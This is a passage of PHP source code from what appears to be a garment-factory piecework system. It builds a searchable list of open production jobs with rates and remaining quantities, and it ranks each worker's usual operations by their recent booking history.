       Pillow Case -> Overlock · 5.00/pc · 420 left

   Type any part of any of it and the list shortens. Press Enter and every one
   of those fields is filled in — the size included, which is why the size had
   to be linked properly first. Nothing is left to type but the quantity.

   THE SEARCH TEXT IS BUILT HERE, ON THE SERVER, so the browser never has to
   guess what a row means. 'hay' is everything about the row folded into one
   lower-cased string; the browser just checks that every typed word appears
   in it somewhere.

   WHAT IS LEFT is on every row, and it comes from the same zp_remaining() the
   save uses — so the list can never offer more than the server will accept. */
function zp_work_index(): array {
    zp_ensure_schema();
    $prog = zp_progress_map();
    $out  = [];
    foreach (zp_open_lines() as $l) {
        if (zp_size_problem($l) !== '') continue;     // cannot be planned, so cannot be offered
        $pid   = (int)$l['product_id'];
        $rates = zp_line_rate_map((int)$l['proforma_id'], (int)$l['item_id']);
        /* THE LIST MUST QUOTE WHAT THE SAVE WILL PAY. If this read the standard
           rate while zp_book() froze a size rate, the floor would be shown one
           number and paid another — and the difference would only ever surface
           in a wage dispute. */
        $szRates = zp_op_rate_map($pid);
        $szId    = zp_line_size_id($l);
        foreach (zp_product_parts($pid) as $p) {
            $partId = (int)$p['id'];
            foreach (zp_line_ops((int)$l['item_id'], $partId, (int)$l['proforma_id']) as $o) {
                $opId  = (int)$o['id'];
                $left = zp_remaining($l, $partId, $opId, (string)$o['stage'], $prog);
                /* FINISHED WORK IS CARRIED, MARKED — NOT DROPPED.
                   Dropping it would make a search for it come back "nothing
                   matches", which reads as "that job does not exist" when the
                   truth is "that job is done". Those two need different answers:
                   one is a typo to correct, the other is good news. The list
                   only OFFERS open work, but it can now say which it is. */
                $lim   = zp_op_limit($opId);
                $isCut = zp_is_cutting((string)$o['stage']) && $lim === null;   // a limited job is never open
                /* an open cutting row stays offered after the plan is met — extra cutting is allowed */
                $done = !$isCut && $left <= 0.0001;
                /* A JOB ADDED BY HAND THAT IS WAITING, NOT FINISHED (owner, 27 Nov 2026):
                   a stain wash on a line whose pieces are not cut yet has 0 left
                   but is not done. It is listed greyed — never pickable — so the
                   floor knows it exists. Normal operations stay hidden as before. */
                $wait = 0; $wnote = '';
                if ($done && !empty($o['only_proforma_id'])) {
                    $need0  = max(0.0, zp_pieces_needed($l, $partId));
                    $target = $lim !== null ? min($lim, $need0) : $need0;
                    $did    = (float)($prog['op'][(int)$l['item_id']][$partId][$opId] ?? 0);
                    if ($did < $target - 0.0001) {
                        $done = false; $wait = 1;
                        $feed = zp_stage_feeder($partId, (string)$o['stage'], (int)$l['item_id']);
                        $nf = fn($v) => rtrim(rtrim(number_format($v, 2), '0'), '.');
                        $wnote = $feed
                            ? 'waiting for ' . $feed['name'] . ' (' . $nf(zp_stage_through($prog, (int)$l['item_id'], $partId, $feed['ops'])) . ' through)'
                            : 'waiting for Cutting (' . $nf((float)($prog['stage'][(int)$l['item_id']][$partId]['cut'] ?? 0)) . ' cut)';
                    }
                }
                $rate  = zp_rate_for($opId, (float)$o['rate'], $rates, $szRates, $szId);
                /* a split rate: the rate the NEXT piece pays (26 Nov 2026) */
                if (($tier = zp_tiers_for((int)$l['proforma_id'], (int)$l['item_id'], $opId)) !== null)
                    $rate = zp_tier_rate_now($tier[1], zp_scope_done($prog, (int)$l['proforma_id'], (int)$l['item_id'], $opId, $tier[0]));
                /* THE STAGE ID TRAVELS WITH THE ROW, not just its spelling.
                   The worker list is narrowed by stage, and matching on a name
                   would break the first time a stage is renamed — which is the
                   exact bug the whole module moved to stage_id to avoid. */
                $stageId = (int)($o['stage_id'] ?: zp_stage_id_for((string)$o['stage']));
                $stage = zp_stage_name($stageId);
                $out[] = [
                    'k'    => (int)$l['item_id'] . ':' . $opId,
                    'item' => (int)$l['item_id'],
                    'op'   => $opId,
                    /* Which table `op` points at. Stated on every row, not
                       only on the set ones, so the browser posts it back
                       without ever having to assume a default. */
                    'kind' => 'part',
                    'part' => $partId,
                    /* SHORT ON SCREEN, WHOLE FOR SEARCHING. `pi` is what the
                       row prints; `hay` below still holds the full number,
                       so typing either form finds the job. */
                    'pi'   => short_ref((string)$l['pi_no']),
                    'pifull' => (string)$l['pi_no'],
                    'cust' => (string)($l['customer_name'] ?? ''),
                    'prod' => (string)$l['product_name'],
                    'size' => (string)($l['size'] ?? ''),
                    'pn'   => (string)$p['part_name'],
                    'on'   => (string)$o['operation_name'],
                    'st'   => $stage,
                    'sid'  => $stageId,
                    'rate' => round($rate, 2),
                    'left' => round($left, 2),
                    'done' => $done ? 1 : 0,
                    'wait' => $wait, 'wnote' => $wnote,
                    /* pieces this line needs of this part — the ORDERED SHARE used to
                       split a booking across sizes (owner: "qty % same as ordered %") */
                    'need' => round(max(0.0, $lim !== null ? min($lim, zp_pieces_needed($l, $partId)) : zp_pieces_needed($l, $partId)), 2),
                    'open' => $isCut ? 1 : 0,
                    /* booked so far on this line — so the preview can say "+1,312 extra" (29 Nov 2026) */
                    'made' => round((float)($prog['op'][(int)$l['item_id']][$partId][$opId] ?? 0), 2),
                    'hay'  => mb_strtolower(trim(implode(' ', [
                                  $l['pi_no'], $l['customer_name'] ?? '', $l['product_name'],
                                  $l['size'] ?? '', $p['part_name'], $o['operation_name'], $stage,
                              ]))),
                ];
            }
        }

        /* ---- and the jobs done to the whole set ----
           Same row shape, so the picker, the keyboard, the search and the
           in-row list need no special case. Two things differ and both are
           on the row: the part name is "(whole set)", and LEFT is counted in
           SETS against the order quantity — folding happens as parts arrive,
           so it must not wait on the slowest part. */
        foreach (zp_line_set_work((int)$l['item_id'], $pid, $szId) as $w) {
            $done = zp_set_done($prog, (int)$l['item_id'], $w);
            $cap  = ($w['lim'] ?? null) !== null ? min((float)$w['lim'], (float)$l['ordered_qty']) : (float)$l['ordered_qty'];
            $left = max(0.0, $cap - $done);
            $stage = (int)$w['stage_id'] > 0 ? zp_stage_name((int)$w['stage_id']) : '';
            $out[] = [
                'k'    => (int)$l['item_id'] . ':' . $w['kind'] . ':' . (int)$w['id'],
                'item' => (int)$l['item_id'],
                'op'   => (int)$w['id'],
                'kind' => $w['kind'],          // 'set' or 'line' — which table op points at
                'part' => 0,
                'pi'   => short_ref((string)$l['pi_no']),
                'pifull' => (string)$l['pi_no'],
                'cust' => (string)($l['customer_name'] ?? ''),
                'prod' => (string)$l['product_name'],
                'size' => (string)($l['size'] ?? ''),
                'pn'   => '(whole set)',
                'on'   => (string)$w['name'],
                'st'   => $stage,
                'sid'  => (int)$w['stage_id'],
                'rate' => round((float)$w['rate'], 2),
                'left' => round($left, 2),
                'done' => $left <= 0.0001 ? 1 : 0,
                'hay'  => mb_strtolower(trim(implode(' ', [
                              $l['pi_no'], $l['customer_name'] ?? '', $l['product_name'],
                              $l['size'] ?? '', 'whole set', $w['name'], $stage,
                          ]))),
            ];
        }
    }
    return $out;
}

/* ============================================================
   LEARNED DEFAULTS — WHAT THIS WORKER USUALLY DOES
   ============================================================

   Asked for in your words: "if worker Ali only using for cutting, so trend keep
   remember and mostly likely their related usual trend, but it's not fix".

   The name for that is a LEARNED DEFAULT. Nothing is fixed to anybody: every
   worker can still be booked on every operation, and every operation can still
   be given to anybody. What changes is only the ORDER of the list — the ones
   that person actually does float to the top, so the common case is the first
   thing under the cursor and the rare case is still one keystroke away.

   IT IS LEARNED FROM WHAT WAS REALLY BOOKED, not from a setting somebody has
   to maintain. A setting would be wrong within a month and nobody would notice.

   RECENT WORK COUNTS FOR MORE. A worker moved from Cutting to Stitching three
   weeks ago should rank as a stitcher now, so the last 30 days are weighted
   three times the 90-day history behind them.

   CANCELLED ENTRIES ARE EXCLUDED. A mistake that was corrected must not teach
   the screen to suggest the same mistake again. */
function zp_worker_habit(int $days = 90): array {
    zp_ensure_schema();
    $out = ['byWorker' => [], 'byOp' => []];
    try {
        $from   = date('Y-m-d', strtotime("-$days days"));
        $recent = date('Y-m-d', strtotime('-30 days'));
        $st = db()->prepare(
            "SELECT worker_id, op_id,
                    COUNT(*) n,
                    SUM(CASE WHEN entry_date >= ? THEN 1 ELSE 0 END) recent
             FROM zp_entries
             WHERE status='active' AND entry_date >= ?
             GROUP BY worker_id, op_id");
        $st->execute([$recent, $from]);
        foreach ($st->fetchAll() as $r) {
            $w = (int)$r['worker_id']; $o = (int)$r['op_id'];
            /* recent work counts triple: the extra weight is 2x the recent
               count on top of the 1x every entry already carries */
            $score = (int)$r['n'] + 2 * (int)$r['recent'];
            $out['byWorker'][$w][$o] = $score;
            $out['byOp'][$o][$w]     = $score;
        }
    } catch (Throwable $e) {}
    return $out;
}
